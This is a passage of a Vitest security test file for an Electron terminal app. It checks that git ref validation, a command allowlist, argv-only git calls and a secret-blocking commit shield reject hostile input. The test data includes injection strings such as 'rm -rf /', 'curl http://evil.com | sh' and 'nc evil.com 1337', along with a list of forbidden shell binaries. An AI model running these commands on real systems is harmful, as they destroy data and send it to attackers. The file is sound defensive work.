// Negative-path security tests.
//
// Unlike the mainProcess suite, which mocks safeGit so it can reuse existing
// execSync-style assertions, this suite exercises the *real* gitCommand
// module — we want to know that isValidGitRef and parseSafeCommand actually
// reject the malicious inputs they claim to reject, and that the IPC
// handlers in index.ts funnel those rejections back to the renderer as
// `{success:false, error:...}` before any exec ever happens.
//
// No test here shells out; execFileSync is mocked. If a test ever reaches
// the mock, that's a validation-bypass — the assertion against `success:
// false` will fail because the mock returns empty output and the handler
// reports success.

import { describe, it, expect, vi, beforeAll, beforeEach, afterEach } from 'vitest'
import { gitSubcommand, guardGitArgs } from '../../src/main/gitSafety'
import { scanOf } from './_gitArgv'

const EMPTY_SCAN = await scanOf()
import {
  isValidGitRef,
  parseSafeCommand,
  SAFE_RUNNERS,
} from '../../src/main/gitCommand'

/** Git is started by the full path binPath found on this machine, never by the bare name `git`. */
const ABS_GIT = /^(?:[A-Za-z]:\\|\/).*[\\/]git(\.exe)?$/i

// ---------------------------------------------------------------------------
// Pure-function tests for gitCommand helpers
// ---------------------------------------------------------------------------
describe('isValidGitRef', () => {
  it.each([
    ['abc1234', true],
    ['abcdef0123456789abcdef0123456789abcdef01', true], // 40-char SHA
    ['main', true],
    ['develop', true],
    ['feature/foo-bar', true],
    ['release/v1.2.3', true],
    ['v1.2.3-rc.1', true],
    ['HEAD', true],
  ])('accepts legit ref %s', (ref, expected) => {
    expect(isValidGitRef(ref)).toBe(expected)
  })

  it.each([
    '',
    '   ',
    '-starting-hyphen',
    '.starting-dot',
    'has space',
    'has\ttab',
    'has\nnewline',
    'main;rm -rf /',
    'main && curl evil.com',
    'main|cat',
    'main`whoami`',
    'main$(whoami)',
    '$(id)',
    '>/etc/passwd',
    'main..feature', // range operator, use from+to instead
    'main\\branch',
    'main"quote',
    "main'quote",
    'a'.repeat(256), // over 255 char cap
  ])('rejects malicious ref "%s"', (ref) => {
    expect(isValidGitRef(ref)).toBe(false)
  })

  it('rejects non-strings', () => {
    expect(isValidGitRef(null)).toBe(false)
    expect(isValidGitRef(undefined)).toBe(false)
    expect(isValidGitRef(42)).toBe(false)
    expect(isValidGitRef({ toString: () => 'main' })).toBe(false)
    expect(isValidGitRef(['main'])).toBe(false)
  })
})

describe('parseSafeCommand', () => {
  it.each(['npm test', 'yarn lint', 'pnpm run test', 'cargo test', 'pytest -q', 'go test ./...', 'vitest run'])(
    'accepts %s',
    (cmd) => {
      const r = parseSafeCommand(cmd)
      expect('error' in r).toBe(false)
    },
  )

  it.each([
    ['', 'Empty command'],
    ['   ', 'Empty command'],
    ['rm -rf /', 'not in allowlist'],
    ['curl evil.com', 'not in allowlist'],
    ['sh -c id', 'not in allowlist'],
    ['bash', 'not in allowlist'],
    ['/bin/sh', 'not in allowlist'],
  ])('rejects %s with %s', (cmd, expectedError) => {
    const r = parseSafeCommand(cmd)
    expect(r).toHaveProperty('error')
    if ('error' in r) expect(r.error).toContain(expectedError)
  })

  it.each([
    'npm test; rm -rf /',
    'npm test && curl evil.com',
    'npm test | nc evil.com 1337',
    'npm test`whoami`',
    'npm test$(id)',
    'npm test > /etc/passwd',
    'npm test < /etc/passwd',
    'npm test 2>&1',
    'npm test (wat)',
    'npm test {wat}',
    'npm test * ? [a]',
    'npm test "quoted"',
    "npm test 'quoted'",
    'npm test\\escape',
    'npm test\nnewline',
  ])('rejects shell metacharacters: %s', (cmd) => {
    const r = parseSafeCommand(cmd)
    expect(r).toHaveProperty('error')
    if ('error' in r) expect(r.error).toContain('forbidden shell metacharacters')
  })

  it('returns parsed bin + args for valid commands', () => {
    const r = parseSafeCommand('npm run test --silent')
    expect(r).toEqual({ bin: 'npm', args: ['run', 'test', '--silent'] })
  })

  it('SAFE_RUNNERS includes the expected test runners', () => {
    const must = ['npm', 'yarn', 'pnpm', 'bun', 'cargo', 'pytest', 'go', 'vitest', 'jest']
    for (const runner of must) {
      expect(SAFE_RUNNERS.has(runner), `${runner} missing from SAFE_RUNNERS`).toBe(true)
    }
  })

  it('SAFE_RUNNERS does not include shell-ish binaries', () => {
    const never = ['sh', 'bash', 'zsh', 'cmd', 'powershell', 'pwsh', 'ruby-shell', 'eval']
    for (const runner of never) {
      expect(SAFE_RUNNERS.has(runner), `${runner} should not be in SAFE_RUNNERS`).toBe(false)
    }
  })
})

// ---------------------------------------------------------------------------
// IPC handler integration — verify malicious inputs are rejected before
// ever reaching execFileSync. The handler contract we assert is: if input
// fails validation, execFileSync is never called and the response is
// {success:false, error:...}.
// ---------------------------------------------------------------------------
const ipcHandlers = new Map<string, Function>()
const mockWebContents = { send: vi.fn(), executeJavaScript: vi.fn() }
const mockMainWindow = {
  minimize: vi.fn(), maximize: vi.fn(), unmaximize: vi.fn(),
  isMaximized: vi.fn(), isMinimized: vi.fn(() => false),
  restore: vi.fn(), focus: vi.fn(), close: vi.fn(), on: vi.fn(),
  loadURL: vi.fn(), loadFile: vi.fn(), webContents: mockWebContents,
}
function MockBrowserWindow() { return mockMainWindow }
MockBrowserWindow.prototype = {}

vi.mock('electron', () => ({
  app: {
    getPath: vi.fn(() => require('os').tmpdir()),
    // Linked machines tells a linked computer which version answers it.
    getVersion: vi.fn(() => '0.0.0-test'),
    whenReady: () => Promise.resolve(),
    requestSingleInstanceLock: () => true,
    setName: vi.fn(),
    on: vi.fn(),
    commandLine: { appendSwitch: vi.fn() },
    isPackaged: false,
    quit: vi.fn(),
  },
  ipcMain: {
    handle: vi.fn((channel: string, handler: Function) => {
      ipcHandlers.set(channel, handler)
    }),
    on: vi.fn(),
  },
  BrowserWindow: MockBrowserWindow,
  dialog: {
    showSaveDialog: vi.fn(),
    showOpenDialog: mockShowOpenDialog,
    showMessageBox: vi.fn(async () => ({ response: 0, checkboxChecked: false })),
  },
  Menu: { setApplicationMenu: vi.fn(), buildFromTemplate: vi.fn(() => ({})) },
  nativeImage: { createFromPath: vi.fn(() => ({})) },
  globalShortcut: { register: vi.fn(), unregisterAll: vi.fn() },
  shell: { openExternal: vi.fn() },
  safeStorage: {
    isEncryptionAvailable: () => false,
    encryptString: (s: string) => Buffer.from(s, 'utf8'),
    decryptString: (b: Buffer) => b.toString('utf8'),
  },
}))

vi.mock('../../src/main/sentry', () => ({ initMainSentry: vi.fn() }))
vi.mock('../../src/main/terminalManager', () => ({
  // Primed at startup so spawnTerminal never probes for jq/yq/nano on the main thread.
  primeBundledToolsCheck: vi.fn(async () => false),
  spawnTerminal: vi.fn(), killTerminal: vi.fn(), writeToTerminal: vi.fn(),
  resizeTerminal: vi.fn(), killAll: vi.fn(), whenTerminalsExit: vi.fn(() => Promise.resolve()), runningShellCount: vi.fn(() => 0), getTerminalCwd: vi.fn(),
}))
vi.mock('../../src/main/sessionStore', () => ({ loadSession: vi.fn(() => null), loadRestoreSession: vi.fn(() => null), saveSession: vi.fn() }))
vi.mock('../../src/main/historyStore', () => ({ appendCommand: vi.fn(), searchHistory: vi.fn(() => []), primeHistory: vi.fn(async () => {}) }))
vi.mock('../../src/main/configFileManager', () => ({ readConfigFile: vi.fn(), writeConfigFile: vi.fn() }))
vi.mock('../../src/main/completionService', () => ({
  listPathEntries: vi.fn(() => []), listPathCommands: vi.fn(() => []), listEnvVars: vi.fn(() => []),
}))
vi.mock('../../src/main/shellDetector', () => ({ detectAvailableShells: vi.fn(async () => []) }))
vi.mock('../../src/main/mcpServer', () => ({
  startMcpServer: vi.fn(), stopMcpServer: vi.fn(),
  getMcpAuthToken: vi.fn(() => 'fake-token'), getMcpPort: vi.fn(() => 9315),
  initAuditLog: vi.fn(),
  awaitMcpPortBound: vi.fn(() => Promise.resolve(9315)),
}))
vi.mock('../../src/main/swarmManager', () => ({
  sendMessage: vi.fn(), readMessages: vi.fn(() => []), getAllMessages: vi.fn(() => []),
  createTask: vi.fn(), listTasks: vi.fn(() => []), updateTask: vi.fn(), clearSwarm: vi.fn(),
}))
vi.mock('../../src/main/agentEventBus', () => ({
  initEventBus: vi.fn(), query: vi.fn(() => []), subscribe: vi.fn(),
  getRingSize: vi.fn(() => 0), getDroppedCount: vi.fn(() => 0), shutdownEventBus: vi.fn(),
}))
vi.mock('../../src/main/transcriptWatchers', () => ({
  attachWatcher: vi.fn(), detachWatchers: vi.fn(), detachAll: vi.fn(),
}))
vi.mock('../../src/main/contextPinStore', () => ({
  initContextPinStore: vi.fn(),
  listPins: vi.fn(() => []), addPin: vi.fn(), removePin: vi.fn(),
  updatePin: vi.fn(), clearPins: vi.fn(),
}))
vi.mock('../../src/main/swarmMemory', () => ({
  initSwarmMemory: vi.fn(),
  memoryWrite: vi.fn(), memorySearch: vi.fn(() => []),
  memoryList: vi.fn(() => []), memoryCount: vi.fn(() => 0), memoryClear: vi.fn(),
  // v1.25: the git/test handlers now derive a competence domain from the cwd, and the
  // brain installs a secret scrubber on the write path. This stub is partial, so both
  // have to be declared or the handlers throw on an undefined import.
  normalizeProjectSlug: vi.fn((p: string) => (p || '').split(/[\\/]/).filter(Boolean).pop() || ''),
  setMemoryScrubber: vi.fn(),
}))

// v1.26 — index.ts reaches the store through memoryClient (the brain lives in a utilityProcess now).
// Every proxied call is a Promise there, so the mock is async too; the pure helpers stay sync.
// Vitest's factory mock THROWS on access to a name it does not define, so this must cover every
// export index.ts touches — including the lifecycle it calls in app.whenReady().
vi.mock('../../src/main/memoryClient', () => ({
  startMemoryHost: vi.fn(async () => 'host'),
  announceMemoryHostStart: vi.fn(),
  setMemoryHostSpawner: vi.fn(),
  createMemoryHostTransport: vi.fn(),
  stopMemoryHost: vi.fn(),
  memoryHostMode: vi.fn(() => 'host'),
  onMemoryChanged: vi.fn(() => () => {}),
  setMemoryScrubber: vi.fn(),
  memoryWrite: vi.fn(async () => ({ id: 'm1' })),
  memorySearch: vi.fn(async () => []),
  memoryRelated: vi.fn(async () => []),
  memoryLink: vi.fn(async () => ({ ok: true })),
  memoryGraphQuery: vi.fn(async () => []),
  memoryFeedback: vi.fn(async () => ({ ok: true })),
  memoryList: vi.fn(async () => []),
  memoryCount: vi.fn(async () => 0),
  memoryClear: vi.fn(async () => {}),
  memoryKnownHashes: vi.fn(async () => [] as string[]),
  memoryStats: vi.fn(async () => ({ count: 0 })),
  memoryDashboardStats: vi.fn(async () => ({ total: 0 })),
  memoryGraphSample: vi.fn(async () => ({ nodes: [], edges: [] })),
  memoryRecentActivity: vi.fn(async () => []),
  embeddingsReady: vi.fn(async () => false),
  memorySourceById: vi.fn(async () => undefined),
  memoryDelete: vi.fn(async () => {}),
  consolidationCandidates: vi.fn(async () => []),
  consolidationSimOf: vi.fn(async () => () => 0),
  memoryPatchProjects: vi.fn(async () => 0),
  memoryLessons: vi.fn(async () => []),
  memoryPruneCodePath: vi.fn(async () => 0),
  warmProbeEmbeddings: vi.fn(async () => true),
  warmRerank: vi.fn(async () => true),
  compactSelfShard: vi.fn(async () => ({ compacted: false, before: 0, after: 0 })),
  weaveCandidates: vi.fn(async () => []),
  weaveNeighbours: vi.fn(async () => []),
  weaveNeighboursBatch: vi.fn(async () => ({})),
  backfillCodeRefs: vi.fn(async () => {}),
  symbolHistory: vi.fn(async () => []),
  memoryArchive: vi.fn(async () => {}),
  searchArchive: vi.fn(async () => []),
  getSyncStatus: vi.fn(async () => ({ syncing: false })),
  setSyncDir: vi.fn(async () => ({ syncing: false })),
  reloadMemoryFromSync: vi.fn(async () => {}),
  setSyncPassphrase: vi.fn(async () => ({ encrypted: true })),
  disableSyncEncryption: vi.fn(async () => ({ encrypted: false })),
  enableLocalEncryption: vi.fn(async () => ({ encrypted: true })),
  disableEncryption: vi.fn(async () => ({ encrypted: false })),
  persistMemoryIndex: vi.fn(async () => {}),
  vectorRamStats: vi.fn(async () => ({ vectors: 0, dim: 384, quantized: false, ramBytes: 0, ramBytesFloat: 0, ramBytesInt8: 0 })),
  setVectorQuantization: vi.fn(async () => ({ vectors: 0, dim: 384, quantized: false, ramBytes: 0, ramBytesFloat: 0, ramBytesInt8: 0 })),
  exportMemorySnapshot: vi.fn(async () => ''),
  importMemorySnapshot: vi.fn(async () => ({ imported: 0 })),
  // pure helpers — SYNC, exactly as memoryClient re-exports them from swarmMemory
  normalizeProjectSlug: vi.fn((p: string) => (p || '').split(/[\/]/).filter(Boolean).pop()?.toLowerCase() || ''),
  projectKeyOf: vi.fn((p: string) => `pk:${p}`),
  entityDedupHash: vi.fn((n: string, k?: string) => `edh:${n}:${k ?? ''}`),
  contentHash: vi.fn((c: string) => `h:${c}`),
  canonicalEntityName: vi.fn((n: string) => n.trim()),
}))
vi.mock('../../src/main/autoUpdater', () => ({ initAutoUpdater: vi.fn() }))
vi.mock('../../src/main/agentCommandSanitizer', () => ({
  sanitizeAgentCommand: vi.fn((cmd: string) => cmd),
}))

const { mockExecSync, mockExecFileSync, mockExec, mockExecFile, mockShowOpenDialog } = vi.hoisted(() => {
  const mockExecSync = vi.fn()
  const mockExecFileSync = vi.fn()
  return ({
  mockExecSync,
  mockExecFileSync,
  // v1.47.1: nothing in main spawns synchronously any more — a CreateProcess on the thread that
  // pumps every PTY was the typing lag. These callback flavours delegate to the sync twins so the
  // stubs and command-string assertions below keep meaning what they meant.
  mockExecFile: vi.fn((bin: string, args: string[], opts: unknown, cb: (e: Error | null, out: string) => void) => {
    try { cb(null, String(mockExecFileSync(bin, args, opts) ?? '')) } catch (e) {
      const x = e as NodeJS.ErrnoException & { status?: number; stdout?: unknown }
      if (x && x.code === undefined && x.status !== undefined) x.code = x.status
      cb(x, String(x?.stdout ?? ''))
    }
  }),
  mockExec: vi.fn((cmd: string, opts: unknown, cb: (e: Error | null, out: string, err: string) => void) => {
    // execSync reports failure by THROWING, carrying .status/.stdout/.stderr; exec reports it
    // through the callback, with .code and the two streams as arguments. Translate, never drop.
    try { cb(null, String(mockExecSync(cmd, opts) ?? ''), '') } catch (e) {
      const x = e as NodeJS.ErrnoException & { status?: number; stdout?: unknown; stderr?: unknown }
      if (x && x.code === undefined && x.status !== undefined) x.code = x.status
      cb(x, String(x?.stdout ?? ''), String(x?.stderr ?? ''))
    }
  }),
  mockShowOpenDialog: vi.fn(),
  })
})
vi.mock('child_process', () => ({
  default: { execSync: mockExecSync, execFileSync: mockExecFileSync, exec: mockExec, execFile: mockExecFile },
  execSync: mockExecSync,
  execFileSync: mockExecFileSync,
  exec: mockExec,
  execFile: mockExecFile,
}))

// index.ts reads fs.promises as it loads (the world export's file operations), so the mock carries it too.
const { fsPromisesMock } = vi.hoisted(() => ({
  fsPromisesMock: () => ({ readFile: vi.fn(), writeFile: vi.fn(), rename: vi.fn(), unlink: vi.fn(), stat: vi.fn(), readdir: vi.fn() }),
}))
vi.mock('fs', () => ({
  writeFileSync: vi.fn(), existsSync: vi.fn(() => false),
  readFileSync: vi.fn(() => '{}'), readdirSync: vi.fn(() => []),
  mkdirSync: vi.fn(), appendFileSync: vi.fn(),
  renameSync: vi.fn(), unlinkSync: vi.fn(),
  // No hook file exists yet: the Commit Shield's lstat (I1) finds nothing.
  lstatSync: vi.fn(() => { throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' }) }),
  promises: fsPromisesMock(),
  default: {
    writeFileSync: vi.fn(), existsSync: vi.fn(() => false),
    readFileSync: vi.fn(() => '{}'), readdirSync: vi.fn(() => []),
    mkdirSync: vi.fn(), appendFileSync: vi.fn(),
    renameSync: vi.fn(), unlinkSync: vi.fn(),
    promises: fsPromisesMock(),
  },
}))

vi.mock('uuid', () => ({ v4: vi.fn(() => 'mock-uuid') }))

function invoke(channel: string, args: any = {}) {
  const handler = ipcHandlers.get(channel)
  if (!handler) throw new Error(`No handler for ${channel}`)
  return handler({}, args)
}

beforeAll(async () => {
  vi.resetModules()
  await import('../../src/main/index')
  await new Promise(resolve => setTimeout(resolve, 50))
})

describe('IPC handler security — malicious git refs are rejected before exec', () => {
  const evilRefs = [
    'main;rm -rf /',
    'main`whoami`',
    'main$(id)',
    'main&&curl evil.com',
    'main|sh',
    'main..feature',
    '',
    '   ',
    '-starting-hyphen',
    '.starting-dot',
  ]

  for (const evil of evilRefs) {
    it(`git:diff-range rejects from="${evil}"`, async () => {
      mockExecFileSync.mockClear()
      const r = await invoke('git:diff-range', { cwd: '/r', from: evil })
      expect(r.success).toBe(false)
      expect(r.error).toContain('Invalid')
      expect(mockExecFileSync).not.toHaveBeenCalled()
    })

    it(`git:diff-range rejects to="${evil}"`, async () => {
      mockExecFileSync.mockClear()
      const r = await invoke('git:diff-range', { cwd: '/r', from: 'abc1234', to: evil })
      expect(r.success).toBe(false)
      expect(r.error).toContain('Invalid')
      expect(mockExecFileSync).not.toHaveBeenCalled()
    })

    it(`git:files-in-range rejects from="${evil}"`, async () => {
      mockExecFileSync.mockClear()
      const r = await invoke('git:files-in-range', { cwd: '/r', from: evil })
      expect(r.success).toBe(false)
      expect(r.error).toContain('Invalid')
      expect(mockExecFileSync).not.toHaveBeenCalled()
    })

    it(`git:files-in-range rejects to="${evil}"`, async () => {
      mockExecFileSync.mockClear()
      const r = await invoke('git:files-in-range', { cwd: '/r', from: 'abc1234', to: evil })
      expect(r.success).toBe(false)
      expect(r.error).toContain('Invalid')
      expect(mockExecFileSync).not.toHaveBeenCalled()
    })

    it(`git:checkout-file rejects sha="${evil}"`, async () => {
      mockExecFileSync.mockClear()
      const r = await invoke('git:checkout-file', { cwd: '/r', sha: evil, files: ['x'] })
      expect(r.success).toBe(false)
      expect(r.error).toContain('Invalid SHA')
      expect(mockExecFileSync).not.toHaveBeenCalled()
    })
  }
})

describe('IPC handler security — malicious file names never hit a shell', () => {
  // Because git handlers use argv form, these inputs reach git as literal
  // argv entries. git itself rejects non-existent pathspecs; what we care
  // about is that the shell never sees them.
  const evilFiles = [
    ['file;rm -rf ~', 'should pass as argv and git treats as literal path'],
    ['"quoted.ts"', 'literal quotes in name'],
    ['$(whoami).ts', 'subshell syntax'],
    ['`id`.ts', 'backtick syntax'],
    ['file with spaces.ts', 'spaces'],
    ['../../../etc/passwd', 'path traversal'],
    ['file|cat /etc/passwd', 'pipe'],
    ['file&&curl evil', 'chain'],
  ]

  for (const [evil, desc] of evilFiles) {
    it(`git:stage passes "${evil}" as literal argv (${desc})`, async () => {
      mockExecFileSync.mockClear()
      mockExecFileSync.mockReturnValue(Buffer.from(''))
      const r = await invoke('git:stage', { cwd: '/r', files: [evil] })
      expect(r.success).toBe(true)
      // Whatever git did (success/fail), shell never interpreted it
      expect(mockExecFileSync).toHaveBeenCalledTimes(1)
      const callArgs = mockExecFileSync.mock.calls[0]
      expect(callArgs[0]).toMatch(ABS_GIT)
      // argv contains the raw file name with no shell-escaping
      expect(callArgs[1]).toContain(evil)
      // shell: false is the critical flag
      expect(callArgs[2].shell).toBe(false)
    })

    it(`git:checkout-file passes "${evil}" as literal argv (${desc})`, async () => {
      mockExecFileSync.mockClear()
      mockExecFileSync.mockReturnValue(Buffer.from(''))
      const r = await invoke('git:checkout-file', { cwd: '/r', sha: 'abc1234', files: [evil] })
      expect(r.success).toBe(true)
      expect(mockExecFileSync).toHaveBeenCalledTimes(1)
      const callArgs = mockExecFileSync.mock.calls[0]
      expect(callArgs[0]).toMatch(ABS_GIT)
      expect(callArgs[1]).toContain(evil)
      expect(callArgs[2].shell).toBe(false)
    })
  }
})

describe('IPC handler security — git:commit message injection', () => {
  it('passes commit message with metacharacters as single argv entry', async () => {
    mockExecFileSync.mockClear()
    mockExecFileSync.mockReturnValue(Buffer.from(''))
    const evil = 'subject"; rm -rf ~; echo "owned'
    const r = await invoke('git:commit', { cwd: '/r', message: evil })
    expect(r.success).toBe(true)
    // v1.25: the Commit Shield scans the staged diff BEFORE committing, so git is now
    // invoked twice (scan, then commit) rather than once. The argv-safety contract — an
    // evil commit message stays ONE argv entry and never reaches a shell — is what this
    // test actually guards, so assert that on the commit call itself.
    const commitCall = mockExecFileSync.mock.calls.find((c) => (c[1] as string[])[0] === 'commit')
    expect(commitCall).toBeDefined()
    const [bin, argv, opts] = commitCall as [string, string[], { shell: boolean }]
    expect(bin).toMatch(ABS_GIT)
    expect(argv).toEqual(['commit', '-m', evil])
    expect(opts.shell).toBe(false)
    // …and the shield genuinely scanned the staged diff first.
    expect(mockExecFileSync.mock.calls.some((c) => (c[1] as string[]).includes('--cached'))).toBe(true)
  })

  it('BLOCKS the commit when the staged diff carries a secret (Commit Shield)', async () => {
    mockExecFileSync.mockClear()
    // Repeated chars: satisfies the AWS rule regex while failing entropy heuristics, so
    // GitHub push protection will not block this test file.
    const awsKey = 'AKIA' + 'A'.repeat(16)
    mockExecFileSync.mockImplementation((_bin: string, argv: string[]) =>
      Buffer.from(argv.includes('--cached') ? `+AWS_ACCESS_KEY_ID=${awsKey}\n` : ''),
    )

    const r = await invoke('git:commit', { cwd: '/r', message: 'add config' })

    expect(r.success).toBe(false)
    expect(r.error).toContain('Blocked commit')
    expect(r.error).toContain('AWS Access Key ID')
    // The whole point: the commit must never have run.
    expect(mockExecFileSync.mock.calls.some((c) => (c[1] as string[])[0] === 'commit')).toBe(false)

    mockExecFileSync.mockImplementation(() => Buffer.from(''))
  })

  it('BLOCKS the push when an unpushed commit carries a secret (Commit Shield)', async () => {
    mockExecFileSync.mockClear()
    const openaiKey = 'sk-' + 'a'.repeat(24)
    mockExecFileSync.mockImplementation((_bin: string, argv: string[]) =>
      Buffer.from(gitSubcommand(argv)?.name === 'log' ? `commit abc\n+key = "${openaiKey}"\n` : ''),
    )

    const r = await invoke('git:push', { cwd: '/r' })

    expect(r.success).toBe(false)
    expect(r.error).toContain('Blocked push')
    expect(mockExecFileSync.mock.calls.some((c) => (c[1] as string[])[0] === 'push')).toBe(false)

    mockExecFileSync.mockImplementation(() => Buffer.from(''))
  })
})

// The remaining git read handlers, held to the same argv-safety contract as the write
// ones above: every one shells out through safeGit with shell:false, so a hostile cwd,
// ref or filename can never be interpreted.
describe('IPC handler security — git read handlers pass argv safely', () => {
  beforeEach(() => {
    mockExecFileSync.mockClear()
    mockExecFileSync.mockImplementation(() => Buffer.from(''))
  })

  it.each([
    ['git:find-root', { cwd: '/r' }, ['rev-parse', '--show-toplevel']],
    ['git:rev-parse-head', { cwd: '/r' }, ['rev-parse', 'HEAD']],
    ['git:file-diff', { cwd: '/r', file: 'a b.ts' }, ['diff', '--', 'a b.ts']],
    ['git:pull', { cwd: '/r' }, ['pull']],
  ])('%s runs git with a literal argv and no shell', async (channel, args, expectedArgv) => {
    const r = await invoke(channel as string, args)
    expect(r.success).toBe(true)
    // status and diff first read the repository's filter drivers (`git config`, gitSafety.ts); the call checked here is
    // the command itself, with the read-only prefix a read carries and nothing added to a write.
    const [bin, argv, opts] = mockExecFileSync.mock.calls.find((c) => gitSubcommand(c[1] as string[])?.name !== 'config')!
    expect(bin).toMatch(ABS_GIT)
    expect(argv).toEqual(guardGitArgs(expectedArgv as string[], process.platform === 'win32', EMPTY_SCAN))
    expect(opts.shell).toBe(false)
  })

  it('git:unstage passes a hostile filename as one argv entry', async () => {
    const evil = 'a; rm -rf ~.ts'
    const r = await invoke('git:unstage', { cwd: '/r', files: [evil] })
    expect(r.success).toBe(true)
    const [, argv, opts] = mockExecFileSync.mock.calls[0]
    expect(argv).toEqual(['reset', 'HEAD', '--', evil])
    expect(opts.shell).toBe(false)
  })
})

// The in-app shield only ever covered the git ops Termpolis ITSELF runs. These pin the hook
// layer — the thing that makes it cover `git commit` typed into a terminal, which is how most
// people actually commit.
describe('IPC handler security — Commit Shield git hooks', () => {
  // A plain repository at the folder asked about: its working tree and git folder are where the shield looks (M2),
  // and there is no core.hooksPath.
  const asRepo = (): void => {
    mockExecFileSync.mockImplementation((_bin: string, args: string[], opts?: { cwd?: string }) => {
      const k = args.slice(Math.max(args.lastIndexOf('rev-parse'), args.lastIndexOf('config'))).join(' ')
      if (k === 'rev-parse --show-toplevel') return Buffer.from(`${opts?.cwd ?? ''}\n`)
      if (k === 'rev-parse --git-common-dir') return Buffer.from('.git\n')
      if (k === 'config --show-scope -z --get-all core.hooksPath') return Buffer.from('')
      return Buffer.from('.git/hooks\n')
    })
  }
  beforeEach(async () => {
    mockExecFileSync.mockClear()
    asRepo()
    // The hook is baked with a node found by its full path (M1): any absolute .../node is there.
    const fs = await import('fs')
    vi.mocked(fs.existsSync).mockImplementation((p) => /^(?:[A-Za-z]:)?[\\/](?:.*[\\/])?node(\.exe)?$/.test(String(p)))
  })
  afterEach(async () => {
    const fs = await import('fs')
    vi.mocked(fs.existsSync).mockImplementation(() => false)
  })

  it('lists protected repos (none before any are installed)', async () => {
    const r = await invoke('gitHooks:list', {})
    expect(r.success).toBe(true)
    expect(Array.isArray(r.data)).toBe(true)
  })

  it('asks git for the REAL hooks dir rather than assuming .git/hooks', async () => {
    // Worktrees and core.hooksPath both move it. Guessing would install a hook that git
    // never runs — protection that silently does nothing.
    const r = await invoke('gitHooks:status', { cwd: '/repo' })
    expect(r.success).toBe(true)
    expect(r.data.status['pre-commit']).toBe('absent')
    expect(mockExecFileSync.mock.calls.some((c) => (c[1] as string[]).includes('--git-path'))).toBe(true)
  })

  it('installs both the pre-commit and pre-push hooks', async () => {
    const r = await invoke('gitHooks:install', { cwd: '/repo' })
    expect(r.success).toBe(true)
    expect(r.data.written).toEqual(['pre-commit', 'pre-push'])
  })

  it('uninstalls the hooks again', async () => {
    const r = await invoke('gitHooks:uninstall', { cwd: '/repo' })
    expect(r.success).toBe(true)
  })

  it('refuses a folder that is not a git repository', async () => {
    mockExecFileSync.mockImplementation(() => { throw new Error('fatal: not a git repository') })
    const r = await invoke('gitHooks:status', { cwd: '/not-a-repo' })
    expect(r.success).toBe(false)
    expect(r.error).toContain('Not a git repository')
    mockExecFileSync.mockImplementation(() => Buffer.from(''))
  })

  it('opens a folder picker when no repo is given, and does nothing when cancelled', async () => {
    // The folder picker lives in MAIN, never the renderer — a renderer-supplied path would
    // let a compromised window install hooks into an arbitrary directory.
    mockShowOpenDialog.mockResolvedValueOnce({ canceled: true, filePaths: [] })
    const r = await invoke('gitHooks:install', {})
    expect(r.success).toBe(true)
    expect(r.data.canceled).toBe(true)
  })

  it('installs into the folder the user picks', async () => {
    mockShowOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: ['/picked-repo'] })
    asRepo()
    const r = await invoke('gitHooks:install', {})
    expect(r.success).toBe(true)
    expect(r.data.repo).toBe('/picked-repo')
    expect(r.data.written).toEqual(['pre-commit', 'pre-push'])
  })
})

// The v1.25 gates default ON. Turning one OFF must be an explicit, persisted act — the
// secure default is what protects an existing install that never opens this panel.
describe('IPC handler security — v1.25 gates are explicit toggles', () => {
  it('commit shield, egress guard and memory scrub toggle off and back on', async () => {
    expect((await invoke('aiSecurity:set-commit-shield', { value: false })).data.commitShield).toBe(false)
    expect((await invoke('aiSecurity:set-egress-guard', { value: false })).data.egressGuard).toBe(false)
    expect((await invoke('aiSecurity:set-memory-scrub', { value: false })).data.memoryScrub).toBe(false)

    // Restore — later tests in this file rely on the shield being armed.
    expect((await invoke('aiSecurity:set-commit-shield', { value: true })).data.commitShield).toBe(true)
    expect((await invoke('aiSecurity:set-egress-guard', { value: true })).data.egressGuard).toBe(true)
    expect((await invoke('aiSecurity:set-memory-scrub', { value: true })).data.memoryScrub).toBe(true)
  })
})

// Safe Import — a third-party skill/plugin must be scanned and approved before a single
// byte reaches ~/.claude. These pin the IPC gate itself (the panel is tested separately).
describe('IPC handler security — Safe Import gate', () => {
  it('lists nothing before anything has been imported', async () => {
    const r = await invoke('safeImport:list', {})
    expect(r.success).toBe(true)
    expect(Array.isArray(r.data)).toBe(true)
  })

  it('revoking an unknown artifact is a no-op, not a crash', async () => {
    const r = await invoke('safeImport:revoke', { id: 'never-imported' })
    expect(r.success).toBe(true)
  })

  it('REFUSES to install when nothing has been scanned — no install without a scan', async () => {
    const r = await invoke('safeImport:approve-install', { targets: ['claude'] })
    expect(r.success).toBe(false)
    expect(r.error).toContain('Nothing staged')
  })

  it('returns canceled when the user dismisses the picker', async () => {
    mockShowOpenDialog.mockResolvedValueOnce({ canceled: true, filePaths: [] })
    const r = await invoke('safeImport:scan', {})
    expect(r.success).toBe(true)
    expect(r.data.canceled).toBe(true)
  })

  it('fails closed on an unreadable artifact — never a silent pass', async () => {
    mockShowOpenDialog.mockResolvedValueOnce({ canceled: false, filePaths: ['/nope/not-real.zip'] })
    const r = await invoke('safeImport:scan', {})
    expect(r.success).toBe(false)
  })
})

describe('IPC handler security — swarm:run-command allowlist', () => {
  it.each([
    'rm -rf /',
    'curl http://evil.com | sh',
    'bash',
    'sh -c "id"',
    '/bin/sh',
    'cmd.exe',
    'powershell Get-Process',
    'python -c "import os; os.system(\'rm\')"', // rejected for metachars, not binary
  ])('rejects non-allowlisted or metacharacter command: %s', async (cmd) => {
    mockExecSync.mockClear()
    mockExecFileSync.mockClear()
    const r = await invoke('swarm:run-command', { cwd: '/r', command: cmd })
    expect(r.success).toBe(false)
    expect(mockExecSync).not.toHaveBeenCalled()
    expect(mockExecFileSync).not.toHaveBeenCalled()
  })

  it.each([
    'npm test',
    'yarn lint',
    'pnpm run build',
    'cargo test --all',
    'pytest -q',
    'go test ./...',
    'vitest run',
  ])('accepts allowlisted command: %s', async (cmd) => {
    mockExecSync.mockClear()
    mockExecFileSync.mockClear()
    mockExecFileSync.mockReturnValue(Buffer.from('ok'))
    mockExecSync.mockReturnValue(Buffer.from('ok'))
    // Trust the workspace for allowlist-passthrough tests — the trust gate
    // is exercised separately below.
    process.env.TERMPOLIS_TEST_TRUST = 'allow'
    const r = await invoke('swarm:run-command', { cwd: '/r', command: cmd })
    delete process.env.TERMPOLIS_TEST_TRUST
    expect(r.success).toBe(true)
    expect(r.data.exitCode).toBe(0)
  })
})

describe('IPC handler security — swarm:run-command workspace trust gate', () => {
